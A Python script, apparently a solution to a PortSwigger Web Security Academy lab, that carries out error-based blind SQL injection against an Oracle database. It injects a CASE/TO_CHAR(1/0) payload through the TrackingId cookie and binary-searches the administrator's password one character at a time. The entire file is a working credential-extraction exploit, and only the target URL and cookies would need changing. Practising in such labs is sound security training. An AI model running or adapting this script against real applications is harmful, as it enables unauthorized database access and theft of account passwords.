#!/usr/bin/env python3
"""
Error-Based Blind SQL Injection - Password Extractor
PortSwigger Web Security Academy - Blind SQL injection with conditional errors

Oracle DB payload: '||(SELECT CASE WHEN SUBSTR(password,<pos>,1)='<char>' THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator')||'
True  → 500 Internal Server Error  (division by zero triggered)
False → 200 OK                     (char doesn't match)
"""

import re
import sys
import string
import requests

TARGET_URL   = "https://<LAB-ID>.web-security-academy.net"
SESSION      = "<your-session-cookie>"
TRACKING_ID  = "<your-tracking-id>"
PASSWORD_LEN = 20
CHARSET      = string.digits + string.ascii_lowercase  # 0-9 then a-z (ASCII order, matches Oracle)

# ---------- helpers ----------

def get_csrf(session: requests.Session) -> str:
    resp = session.get(f"{TARGET_URL}/login", cookies={"session": SESSION})
    m = re.search(r'name="csrf"\s+value="([^"]+)"', resp.text)
    if not m:
        raise RuntimeError("CSRF token not found")
    return m.group(1)

def inject(session: requests.Session, condition: str) -> bool:
    """
    Wraps `condition` in the Oracle error-based CASE payload.
    Returns True when the condition holds (500 response).
    """
    payload = (
        f"{TRACKING_ID}'"
        f"||(SELECT CASE WHEN {condition} THEN TO_CHAR(1/0) ELSE '' END"
        f" FROM users WHERE username='administrator')||'"
    )
    cookies = {"TrackingId": payload, "session": SESSION}
    csrf    = get_csrf(session)
    data    = {"csrf": csrf, "username": "administrator", "password": "x"}

    resp = session.post(
        f"{TARGET_URL}/login",
        cookies=cookies,
        data=data,
        allow_redirects=False,
    )
    return resp.status_code == 500

# ---------- extraction ----------

def get_char(session: requests.Session, pos: int) -> str | None:
    """Binary search over CHARSET for the character at position `pos`."""
    lo, hi = 0, len(CHARSET) - 1
    while lo <= hi:
        mid = (lo + hi) // 2
        char = CHARSET[mid]
        # Is the real char strictly after `char` in the charset?
        if inject(session, f"SUBSTR(password,{pos},1)>'{char}'"):
            lo = mid + 1
        else:
            # Is it exactly `char`?
            if inject(session, f"SUBSTR(password,{pos},1)='{char}'"):
                return char
            hi = mid - 1
    return None

def extract_password(session: requests.Session) -> str:
    password = ""
    for pos in range(1, PASSWORD_LEN + 1):
        char = get_char(session, pos)
        if char is None:
            print(f"[-] Could not resolve char at position {pos}, stopping.")
            break
        password += char
        print(f"[+] pos {pos:>2}/{PASSWORD_LEN}  char='{char}'  so far: {password}")
        sys.stdout.flush()
    return password

# ---------- main ----------

def main():
    session = requests.Session()
    session.headers.update({
        "User-Agent": (
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36"
        ),
        "Accept": "text/html,application/xhtml+xml",
    })

    print(f"[*] Extracting {PASSWORD_LEN}-char password via error-based blind SQLi...")
    password = extract_password(session)

    print(f"\n{'='*40}")
    print(f"[+] Administrator password: {password}")
    print(f"{'='*40}")

if __name__ == "__main__":
    main()
